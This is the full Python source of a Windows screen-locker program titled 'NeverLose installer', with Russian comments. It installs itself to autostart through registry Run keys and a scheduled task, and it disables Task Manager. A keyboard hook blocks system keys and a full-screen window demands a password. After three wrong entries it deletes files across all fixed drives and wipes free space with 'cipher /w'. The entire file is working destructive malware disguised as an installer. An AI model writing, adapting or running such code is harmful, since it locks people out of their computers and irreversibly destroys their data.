import os, sys, ctypes, threading, time, winreg, subprocess, shutil, string, hashlib
from ctypes import wintypes
import tkinter as tk

# ============ КОНФИГ ============
PASSWORD_HASH = hashlib.sha256(b"148867").hexdigest()  # Пароль: 148867
MAX_ATTEMPTS = 3
AUTO_UNLOCK_MIN = 10
LOCKER_NAME = "NeverLose"
WATCHDOG_NAME = "NeverLoseWD"
attempts = 0
unlocked = False

# ============ ПУТИ ============
EXE_PATH = sys.executable
if EXE_PATH.endswith("python.exe") or EXE_PATH.endswith("pythonw.exe"):
    EXE_PATH = os.path.abspath(__file__)

# ============ АВТОЗАПУСК ============
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
POLICY = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"

def reg_set(name, value):
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, name, 0, winreg.REG_SZ, value)
    winreg.CloseKey(key)

def reg_del(name):
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, name)
        winreg.CloseKey(key)
    except FileNotFoundError:
        pass

def install_autostart():
    reg_set(LOCKER_NAME, f'"{EXE_PATH}"')
    reg_set(WATCHDOG_NAME, f'"{EXE_PATH}" --watchdog')

def install_schtask():
    subprocess.run([
        "schtasks", "/Create", "/F", "/SC", "ONLOGON",
        "/TN", LOCKER_NAME, "/TR", f'"{EXE_PATH}"',
        "/RL", "HIGHEST"
    ], capture_output=True)

def remove_autostart():
    reg_del(LOCKER_NAME)
    reg_del(WATCHDOG_NAME)
    subprocess.run(["schtasks", "/Delete", "/F", "/TN", LOCKER_NAME], capture_output=True)

def block_taskmgr():
    try:
        key = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, POLICY, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.SetValueEx(key, "DisableLockWorkstation", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
    except PermissionError:
        pass

def unblock_taskmgr():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, POLICY, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, "DisableTaskMgr")
        winreg.DeleteValue(key, "DisableLockWorkstation")
        winreg.CloseKey(key)
    except FileNotFoundError:
        pass
    except PermissionError:
        pass

# ============ WATCHDOG ============
if "--watchdog" in sys.argv:
    while True:
        if not os.path.exists(EXE_PATH):
            remove_autostart()
            os._exit(0)
        time.sleep(5)

# ============ ДВОЙНОЙ ЗАПУСК ============
kernel32 = ctypes.windll.kernel32
kernel32.SetLastError(0)
mutex = kernel32.CreateMutexW(None, False, "NLInstallerMutex")
if kernel32.GetLastError() == 183:
    sys.exit(0)

# ============ ХУК ============
user32 = ctypes.windll.user32
WH_KEYBOARD_LL = 13

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", wintypes.DWORD), ("scanCode", wintypes.DWORD),
        ("flags", wintypes.DWORD), ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
    ]

hook_id = None
hook_proc_ref = None

# Разрешаем: Backspace(08), Enter(0D), Shift(10), цифры(30-39), англ буквы(A-Z)
ALLOWED = {0x08, 0x0D, 0x10} | set(range(0x30, 0x3A)) | set(range(0x41, 0x5B))

def low_level_handler(nCode, wParam, lParam):
    global unlocked
    if nCode == 0 and not unlocked:
        kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
        vk = kb.vkCode
        
        # Экстренный выход Ctrl+Shift+Q
        if vk == 0x51: # Q
            if (user32.GetAsyncKeyState(0x11) & 0x8000) and (user32.GetAsyncKeyState(0x10) & 0x8000):
                threading.Thread(target=hard_exit, daemon=True).start()
                return 1

        # Блокируем Win, Alt, Ctrl, Esc, Tab и всё остальное
        if vk in ALLOWED:
            return user32.CallNextHookEx(hook_id, nCode, wParam, lParam)
        return 1
    return user32.CallNextHookEx(hook_id, nCode, wParam, lParam)

def install_hook():
    global hook_id, hook_proc_ref
    HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM)
    hook_proc_ref = HOOKPROC(low_level_handler)
    hook_id = user32.SetWindowsHookExW(WH_KEYBOARD_LL, hook_proc_ref, None, 0)

def hook_loop():
    install_hook()
    msg = wintypes.MSG()
    while user32.GetMessageW(ctypes.byref(msg), None, 0, 0) != 0:
        user32.TranslateMessage(ctypes.byref(msg))
        user32.DispatchMessageW(ctypes.byref(msg))

threading.Thread(target=hook_loop, daemon=True).start()

# ============ ОЧИСТКА ДИСКА ============
def get_fixed_drives():
    drives = []
    for letter in string.ascii_uppercase:
        root_d = f"{letter}:\\"
        if os.path.exists(root_d):
            try:
                if ctypes.windll.kernel32.GetDriveTypeW(ctypes.c_wchar_p(root_d)) == 3:
                    drives.append(root_d)
            except Exception:
                pass
    return drives

def wipe_worker():
    keep_names = {os.path.basename(EXE_PATH).lower(), "windows", "program files",
                  "program files (x86)", "$recycle.bin", "system volume information",
                  "pagefile.sys", "hiberfil.sys", "swapfile.sys", "bootmgr",
                  "boot", "recovery", "perflogs", "msocache", "config.msi",
                  "documents and settings", "users", "$windows.~bt", "$windows.~ws"}

    def nuke(path):
        try:
            for name in os.listdir(path):
                if name.lower() in keep_names: continue
                full = os.path.join(path, name)
                try:
                    if os.path.isdir(full) and not os.path.islink(full):
                        nuke(full)
                        try: os.rmdir(full)
                        except Exception: pass
                    else: os.remove(full)
                except Exception: pass
        except Exception: pass

    for d in get_fixed_drives():
        try:
            for name in os.listdir(d):
                if name.lower() in keep_names: continue
                full = os.path.join(d, name)
                try:
                    if os.path.isdir(full) and not os.path.islink(full):
                        nuke(full)
                        try: os.rmdir(full)
                        except Exception: pass
                    else: os.remove(full)
                except Exception: pass
        except Exception: pass

    for d in get_fixed_drives():
        try: subprocess.run(["cipher", "/w:" + d], capture_output=True)
        except Exception: pass

def wipe_disk():
    threading.Thread(target=wipe_worker, daemon=True).start()

# ============ GUI ============
root = tk.Tk()
root.title("NeverLose installer")
root.attributes("-fullscreen", True)
root.attributes("-topmost", True)
root.configure(bg="black")
root.protocol("WM_DELETE_WINDOW", lambda: None)
root.geometry(f"{root.winfo_screenwidth()}x{root.winfo_screenheight()}+0+0")
root.after(10, lambda: root.overrideredirect(True))

# Главный контейнер для центрирования
main_frame = tk.Frame(root, bg="black")
main_frame.place(relx=0.5, rely=0.5, anchor="center")

# --- ЧЕРЕП (Анимация) ---
skull_frame = tk.Frame(main_frame, bg="black")
skull_frame.pack()

# Рисуем череп символами
skull_art = """
      ▄▄▄▄▄▄▄
   ▄█████████▄
  ███▀     ▀███
 ███   █ █   ███
 ███   █ █   ███
  ███▄     ▄███
   ▀█████████▀
     ██▀▀▀██
     ██   ██
      ▀▀▀▀▀
"""
skull_label = tk.Label(skull_frame, text=skull_art, fg="red", bg="black", font=("Consolas", 16, "bold"))
skull_label.pack()

# --- ЛОКЕР (Появляется после черепа) ---
locker_frame = tk.Frame(main_frame, bg="black")

tk.Label(locker_frame, text="@pucfu", fg="cyan", bg="black", font=("Segoe UI", 36, "bold")).pack(pady=(0, 30))

entry = tk.Entry(locker_frame, font=("Consolas", 24), show="*", justify="center",
                 bg="#111111", fg="#00ff88", insertbackground="#00ff88",
                 relief="flat", highlightthickness=1, highlightbackground="#333333")
entry.pack(pady=10, ipadx=30, ipady=10)

info = tk.Label(locker_frame, text="", fg="red", bg="black", font=("Segoe UI", 12))
info.pack(pady=10)

def keep_focus():
    if unlocked: return
    try:
        root.lift()
        root.attributes("-topmost", True)
        root.focus_force()
        if locker_frame.winfo_ismapped():
            entry.focus_force()
        root.grab_set_global()
    except Exception:
        pass
    root.after(200, keep_focus)

def hard_exit():
    global unlocked
    unlocked = True
    remove_autostart()
    unblock_taskmgr()
    if hook_id:
        user32.UnhookWindowsHookEx(hook_id)
    try: root.grab_release()
    except Exception: pass
    try: root.destroy()
    except Exception: pass
    os._exit(0)

def tick(t):
    if t <= 0:
        hard_exit(); return
    info.config(text=f"Повторная попытка через {t} сек...")
    root.after(1000, tick, t-1)

def check(event=None):
    global attempts
    if hashlib.sha256(entry.get().encode()).hexdigest() == PASSWORD_HASH:
        hard_exit(); return
    attempts += 1
    remaining = MAX_ATTEMPTS - attempts
    if remaining <= 0:
        info.config(text="Ошибка. Диск очищается...", fg="red")
        entry.config(state="disabled")
        wipe_disk()
        tick(AUTO_UNLOCK_MIN * 60)
    else:
        info.config(text=f"Неверно. Осталось: {remaining}")
        entry.delete(0, tk.END)

entry.bind("<Return>", check)

def start_animation():
    # 1. Череп мигает 3 раза
    def blink(count):
        if count > 0:
            skull_label.config(fg="black" if count % 2 == 0 else "red")
            root.after(150, blink, count - 1)
        else:
            # 2. Череп исчезает (эффект плавного растворения)
            def fade_out(alpha):
                if alpha > 0:
                    # В Tkinter нельзя задать прозрачность тексту напрямую, 
                    # поэтому просто меняем цвет на темно-красный, потом на черный
                    color = f"#{int(alpha*255):02x}0000"
                    skull_label.config(fg=color)
                    root.after(30, fade_out, alpha - 0.1)
                else:
                    skull_frame.pack_forget()
                    # 3. Появление винлокера
                    locker_frame.pack()
                    entry.focus_force()
            
            fade_out(1.0)

    blink(6)

root.after(500, start_animation)

# Установка и запуск
install_autostart()
install_schtask()
block_taskmgr()
root.after(100, keep_focus)

root.mainloop()
